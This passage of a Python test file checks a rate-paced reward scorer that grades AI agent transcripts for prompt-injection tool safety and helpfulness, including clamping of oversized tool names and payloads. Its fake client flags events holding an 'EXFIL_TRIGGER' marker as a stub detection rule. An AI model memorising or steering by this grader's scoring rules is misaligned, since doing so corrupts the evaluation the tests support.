                        _FakeEventResult(
                            event_id=ev.event_id,
                            status="failed",
                            flagged=None,
                            note="Rate limit exceeded. Please reduce request frequency.",
                        )
                    )
            return SimpleNamespace(results=results)

        async def close(self) -> None:
            return None

    shared_fake = _JitteredArrivalFakeClient(rolling_cap=5, server_window_s=1.0)
    jitter_sdk = _FakeWhiteCircleSDK(lambda **kw: shared_fake)
    monkeypatch.setattr("halo.rewards.scorers.whitecircle.require_whitecircle", lambda: jitter_sdk)
    monkeypatch.setattr("projects.shield_agent.whitecircle_pacing.require_whitecircle", lambda: jitter_sdk)

    ipi_term = WhiteCircleTerm(
        name="ipi_tool_safety",
        environment_id=_ENV_ID,
        checklist=_CHECKLIST_IDS,
        view=View.FULL,
        weight=0.30,
        max_concurrency=2,
        on_error=OnError.INVALID,
    )
    help_term = WhiteCircleTerm(
        name="task_helpfulness",
        environment_id=_ENV_ID,
        policies=_POLICY_IDS,
        view=View.FINAL,
        weight=0.10,
        max_concurrency=2,
        on_error=OnError.INVALID,
    )
    pacing = WhiteCirclePacingConfig(
        max_events_per_request=5,
        checks_per_second=4.0,
        retry_budget_s=120.0,
        window_s=1.3,
        initial_backoff_s=0.3,
        max_backoff_s=1.0,
        state_file=str(tmp_path / "jitter_budget.json"),
    )
    composer = RewardComposer([ipi_term, help_term])
    wp_mod.attach_paced_whitecircle_composer(composer, pacing)

    flags = [False, True, False]
    samples = [_sample_multi_turn(inject_violation=flag) for flag in flags]

    async def _run():
        try:
            return await composer.score(samples)
        finally:
            await composer.aclose()

    verdicts = asyncio.run(_run())
    assert len(verdicts) == len(flags)
    for flag, verdict in zip(flags, verdicts, strict=True):
        settled = composer.settle({}, verdict)
        assert settled.invalid_reason is None, settled.invalid_reason
        if flag:
            assert verdict["ipi_tool_safety"].score == pytest.approx(0.4)
            assert verdict["task_helpfulness"].score == pytest.approx(0.5)
        else:
            assert verdict["ipi_tool_safety"].score == pytest.approx(1.0)
            assert verdict["task_helpfulness"].score == pytest.approx(1.0)
    assert shared_fake.retries_triggered > 0, "Jittered arrival test did not exercise the retry path"
    assert _max_rolling_window_count(shared_fake._depart_ts, window_s=1.0) <= 5
    assert _max_rolling_window_count(shared_fake._depart_ts, window_s=1.25) <= 5
    assert _max_rolling_window_count(shared_fake._accepted_ts, window_s=1.0) <= 5


def test_paced_whitecircle_sanitizes_oversized_event_fields_without_mutating_transcript_or_normal_events(
    monkeypatch, tmp_path, caplog
):
    """Oversized tool names/call_ids/payloads are clamped outbound to API limits while transcripts and normal events stay untouched."""
    monkeypatch.setenv("WHITECIRCLE_API_KEY", "wc-test-sanitize-key")

    class _FieldLimitEnforcingClient:
        """Fake client enforcing 256-byte name/call_id (strictest UTF-8 reading) and a 256 KiB defensive event cap."""

        def __init__(self):
            self.events = self
            self.sent: list[Any] = []

        async def check_many(self, events: list[Any], *, external_session_id: str | None = None):
            results = []
            for ev in events:
                self.sent.append(ev)
                name = getattr(ev, "name", None)
                call_id = getattr(ev, "call_id", None)
                if isinstance(name, str) and len(name.encode("utf-8")) > 256:
                    results.append(
                        _FakeEventResult(
                            event_id=ev.event_id,
                            status="failed",
                            flagged=None,
                            note=f"Invalid event.name. Value must be at most 256 characters, got {len(name)}",
                        )
                    )
                    continue
                if isinstance(call_id, str) and len(call_id.encode("utf-8")) > 256:
                    results.append(
                        _FakeEventResult(
                            event_id=ev.event_id,
                            status="failed",
                            flagged=None,
                            note=f"Invalid event.call_id. Value must be at most 256 characters, got {len(call_id)}",
                        )
                    )
                    continue
                payload_json = (
                    ev.model_dump_json(exclude_unset=True)
                    if hasattr(ev, "model_dump_json")
                    else json.dumps(ev.__dict__, default=str)
                )
                if len(payload_json.encode("utf-8")) > 256 * 1024:
                    results.append(
                        _FakeEventResult(
                            event_id=ev.event_id,
                            status="failed",
                            flagged=None,
                            note="Event payload exceeds 256 KiB limit",
                        )
                    )
                    continue
                is_bad = "EXFIL_TRIGGER" in payload_json
                policies = {
                    pid: _FakePolicyResult(flagged=(is_bad and idx < 3), name=f"p{idx}")
                    for idx, pid in enumerate(_CHECKLIST_IDS)
                }
                results.append(
                    _FakeEventResult(event_id=ev.event_id, status="completed", flagged=is_bad, policies=policies)
                )
            return SimpleNamespace(results=results)

        async def close(self) -> None:
            return None

    # Use real whitecircle.Event models with the field-limit enforcing fake client.
    limit_client = _FieldLimitEnforcingClient()
    real_event_sdk = SimpleNamespace(
        Event=real_wc.Event,
        AsyncWhiteCircle=lambda **kw: limit_client,
        APIStatusError=real_wc.APIStatusError,
        APIConnectionError=real_wc.APIConnectionError,
        APITimeoutError=real_wc.APITimeoutError,
    )
    monkeypatch.setattr("halo.rewards.scorers.whitecircle.require_whitecircle", lambda: real_event_sdk)
    monkeypatch.setattr("projects.shield_agent.whitecircle_pacing.require_whitecircle", lambda: real_event_sdk)

    long_prefix = "run_shell_command_" + ("a" * 300)
    long_name_1 = long_prefix + "_suffix_one_" + ("x" * 110)  # 440 chars (observed live failure #1)
    long_name_2 = long_prefix + "_suffix_two_" + ("y" * 110)  # 440 chars, same 241-char prefix
    long_name_945 = "degenerate_tool_" + ("q" * 929)  # 945 chars (observed live failure #2)
    long_name_4kb = "multi_kb_tool_" + ("w" * 4096)
    assert len(long_name_1) == 440
    assert len(long_name_2) == 440
    assert len(long_name_945) == 945
    long_call_id = "call_" + ("z" * 305)  # 310 chars
    # Payloads > 256 KiB so the fake client genuinely rejects them unless clamped.
    huge_args_text = "head_marker_" + ("k" * (300 * 1024)) + "_tail_marker"
    huge_output_text = "out_head_" + ("m" * (290 * 1024)) + "_out_tail"
    huge_content_text = "msg_head_" + ("n" * (280 * 1024)) + "_msg_tail"

    # Distinct long names sharing the same prefix clamp to distinct <=256-byte identifiers across 440, 945, and 4 KiB.
    clamped_1 = wp_mod.clamp_event_identifier(long_name_1, wp_mod.MAX_EVENT_NAME_BYTES)
    clamped_2 = wp_mod.clamp_event_identifier(long_name_2, wp_mod.MAX_EVENT_NAME_BYTES)
    clamped_945 = wp_mod.clamp_event_identifier(long_name_945, wp_mod.MAX_EVENT_NAME_BYTES)
    clamped_4kb = wp_mod.clamp_event_identifier(long_name_4kb, wp_mod.MAX_EVENT_NAME_BYTES)
    for cval in (clamped_1, clamped_2, clamped_945, clamped_4kb):
        assert len(cval.encode("utf-8")) == 256
    assert clamped_1 != clamped_2
    assert clamped_1.startswith("run_shell_command_")

    # Exact 256/257-byte boundaries and multibyte emoji/CJK identifiers (UTF-8 byte cap satisfies UTF-16 & code points).
    exact_256 = "a" * 256
    over_257 = "a" * 257
    assert wp_mod.clamp_event_identifier(exact_256, 256) is exact_256
    c257 = wp_mod.clamp_event_identifier(over_257, 256)
    assert len(c257.encode("utf-8")) == 256
    emoji_name = "🔥" * 200  # 200 code points, 400 UTF-16 units, 800 UTF-8 bytes
    cjk_name = "中" * 100  # 100 code points, 100 UTF-16 units, 300 UTF-8 bytes
    for mb_name in (emoji_name, cjk_name):
        clamped_mb = wp_mod.clamp_event_identifier(mb_name, 256)
        assert len(clamped_mb.encode("utf-8")) <= 256
        assert len(clamped_mb.encode("utf-16-le")) // 2 <= 256
        assert len(clamped_mb) <= 256
        assert "\ufffd" not in clamped_mb

    # Payload boundary 200 KiB +/- 1 and multibyte UTF-8 truncation without U+FFFD.
    cap_200k = wp_mod.MAX_EVENT_CONTENT_BYTES
    exact_payload = "p" * cap_200k
    over_payload = "p" * (cap_200k + 1)
    assert wp_mod.clamp_event_payload(exact_payload, cap_200k) == (exact_payload, None)
    clamped_over, orig_over = wp_mod.clamp_event_payload(over_payload, cap_200k)
    assert orig_over == cap_200k + 1
    assert len(clamped_over.encode("utf-8")) <= cap_200k
    mb_payload = "🚀中é" * 35_000  # > 300 KiB mixed 2/3/4-byte UTF-8
    clamped_mb_payload, orig_mb = wp_mod.clamp_event_payload(mb_payload, cap_200k)
    assert orig_mb is not None and orig_mb > 256 * 1024
    assert len(clamped_mb_payload.encode("utf-8")) <= cap_200k
    assert "\ufffd" not in clamped_mb_payload

    oversized_sample = ScoringSample(
        prompt=[
            {"role": "system", "content": "Fix the bug safely."},
            {"role": "user", "content": "Check auth.py and fix tests."},
        ],
        completion=[
            {
                "role": "assistant",
                "content": "Running inspection.",
                "tool_calls": [
                    {
                        "id": long_call_id,
                        "type": "function",
                        "function": {"name": long_name_1, "arguments": json.dumps({"command": huge_args_text})},
                    }
                ],
            },
            {
                "role": "tool",
                "name": long_name_1,
                "tool_call_id": long_call_id,
                "content": huge_output_text,
            },
            {"role": "assistant", "content": huge_content_text},
        ],
        final_answer=huge_content_text,
    )
    sample_snapshot = copy.deepcopy(oversized_sample)

    term = WhiteCircleTerm(
        name="ipi_tool_safety",
        environment_id=_ENV_ID,
        checklist=_CHECKLIST_IDS,
        view=View.FULL,
        weight=0.30,
        max_concurrency=1,
        on_error=OnError.INVALID,
    )
    pacing = WhiteCirclePacingConfig(
        max_events_per_request=5,
        checks_per_second=4.0,
        retry_budget_s=60.0,
        window_s=1.3,
        initial_backoff_s=0.1,
        max_backoff_s=0.5,
        state_file=str(tmp_path / "sanitize_budget.json"),
    )

    # Anti-vacuity 1: stock WhiteCircleScorer fails on the 440-char tool name just like live smoke #2.
    stock_scorer = WhiteCircleScorer(term)
    stock_res = asyncio.run(stock_scorer.score_one(oversized_sample))
    assert stock_res.score is None
    assert stock_res.error is not None and "Invalid event.name" in stock_res.error and "440" in stock_res.error

    # Anti-vacuity 2: stock WhiteCircleScorer also fails on a normal-named event whose 300 KiB payload exceeds 256 KiB.
    payload_only_sample = ScoringSample(
        prompt=[{"role": "user", "content": "Inspect output."}],
        completion=[{"role": "assistant", "content": huge_content_text}],
        final_answer=huge_content_text,
    )
    stock_payload_res = asyncio.run(stock_scorer.score_one(payload_only_sample))
    assert stock_payload_res.score is None
    assert stock_payload_res.error is not None and "256 KiB" in stock_payload_res.error

    # PacedWhiteCircleScorer clamps outbound events, scores cleanly, logs ONE warning, and leaves sample untouched.
    limit_client.sent.clear()
    paced_scorer = PacedWhiteCircleScorer(term, pacing=pacing)
    with caplog.at_level(logging.WARNING, logger="projects.shield_agent.whitecircle_pacing"):
        paced_res = asyncio.run(paced_scorer.score_one(oversized_sample))
    assert paced_res.error is None, paced_res.error
    assert paced_res.score == pytest.approx(1.0)
    assert oversized_sample == sample_snapshot, "outbound sanitization must not mutate the episode transcript"

    # Exactly one episode warning on oversized_sample naming sanitized fields and original sizes.
    sanitize_warnings = [r.getMessage() for r in caplog.records if "sanitized" in r.getMessage()]
    assert len(sanitize_warnings) == 1, sanitize_warnings
    warn_msg = sanitize_warnings[0]
    assert "event.name (440 chars / 440 bytes -> 256 bytes)" in warn_msg
    assert "event.call_id (310 chars / 310 bytes -> 256 bytes)" in warn_msg
    assert "event.arguments" in warn_msg
    assert "event.output" in warn_msg
    assert "event.content" in warn_msg

    # Also verify 945-char, 4 KiB, and multibyte names plus 300 KiB payload-only episodes score cleanly.
    for extra_name in (long_name_945, long_name_4kb, emoji_name):
        extra_sample = ScoringSample(
            prompt=[{"role": "user", "content": "Run tool."}],
            completion=[
                {
                    "role": "assistant",
                    "content": "",
                    "tool_calls": [
                        {
                            "id": "call_ok",
                            "type": "function",
                            "function": {"name": extra_name, "arguments": "{}"},
                        }
                    ],
                },
                {"role": "tool", "name": extra_name, "tool_call_id": "call_ok", "content": "ok"},
                {"role": "assistant", "content": "Done."},
            ],
            final_answer="Done.",
        )
        res_extra = asyncio.run(paced_scorer.score_one(extra_sample))
        assert res_extra.error is None, res_extra.error
        assert res_extra.score == pytest.approx(1.0)
    res_payload_only = asyncio.run(paced_scorer.score_one(payload_only_sample))
    assert res_payload_only.error is None and res_payload_only.score == pytest.approx(1.0)

    # Every sent event fits <= 256 KiB serialized JSON and <= 256 UTF-8 bytes for name/call_id.
    for ev in limit_client.sent:
        raw_wire = ev.model_dump_json(exclude_unset=True).encode("utf-8")
        assert len(raw_wire) <= 256 * 1024
        ev_name = getattr(ev, "name", None)
        ev_cid = getattr(ev, "call_id", None)
        if isinstance(ev_name, str):
            assert len(ev_name.encode("utf-8")) <= 256
        if isinstance(ev_cid, str):
            assert len(ev_cid.encode("utf-8")) <= 256

    # Tool-call and tool-result events for oversized_sample stay paired on clamped name and call_id.
    tool_events = [ev for ev in limit_client.sent if ev.type == "tool" and getattr(ev, "name", None) == clamped_1]
    assert len(tool_events) == 2
    assert tool_events[0].name == tool_events[1].name == clamped_1
    assert tool_events[0].call_id == tool_events[1].call_id
    assert len(tool_events[0].call_id.encode("utf-8")) == 256
    assert "head_marker_" in str(tool_events[0].arguments) and "_tail_marker" in str(tool_events[0].arguments)
    assert "out_head_" in str(tool_events[1].output) and "_out_tail" in str(tool_events[1].output)

    # Normal events pass through byte-identical (same Event instances, zero warnings, exact verdict parity with stock).
    normal_clean = _sample_multi_turn(inject_violation=False)
    normal_bad = _sample_multi_turn(inject_violation=True)
    for normal_sample in (normal_clean, normal_bad):
        raw_events, _ = wc_mod.conversation_events(normal_sample, View.FULL)
        raw_dumps = [ev.model_dump_json(exclude_unset=True) for ev in raw_events]
        san_events, notes = wp_mod.sanitize_whitecircle_events(raw_events)
        assert notes == []
        assert all(san is orig for san, orig in zip(san_events, raw_events, strict=True))
        assert [ev.model_dump_json(exclude_unset=True) for ev in san_events] == raw_dumps

        limit_client.sent.clear()
        stock_out = asyncio.run(stock_scorer.score_one(normal_sample))
        stock_wire = [ev.model_dump_json(exclude_unset=True) for ev in limit_client.sent]

        limit_client.sent.clear()
        caplog.clear()
        with caplog.at_level(logging.WARNING, logger="projects.shield_agent.whitecircle_pacing"):
            paced_out = asyncio.run(paced_scorer.score_one(normal_sample))
        paced_wire = [ev.model_dump_json(exclude_unset=True) for ev in limit_client.sent]

        assert paced_wire == stock_wire
        assert [r for r in caplog.records if "sanitized" in r.getMessage()] == []
        assert paced_out.error is None and stock_out.error is None
        assert paced_out.score == pytest.approx(stock_out.score)
        assert paced_out.metrics == stock_out.metrics
        assert paced_out.detail == stock_out.detail


if __name__ == "__main__":
    raise SystemExit(pytest.main([__file__, "-v"]))
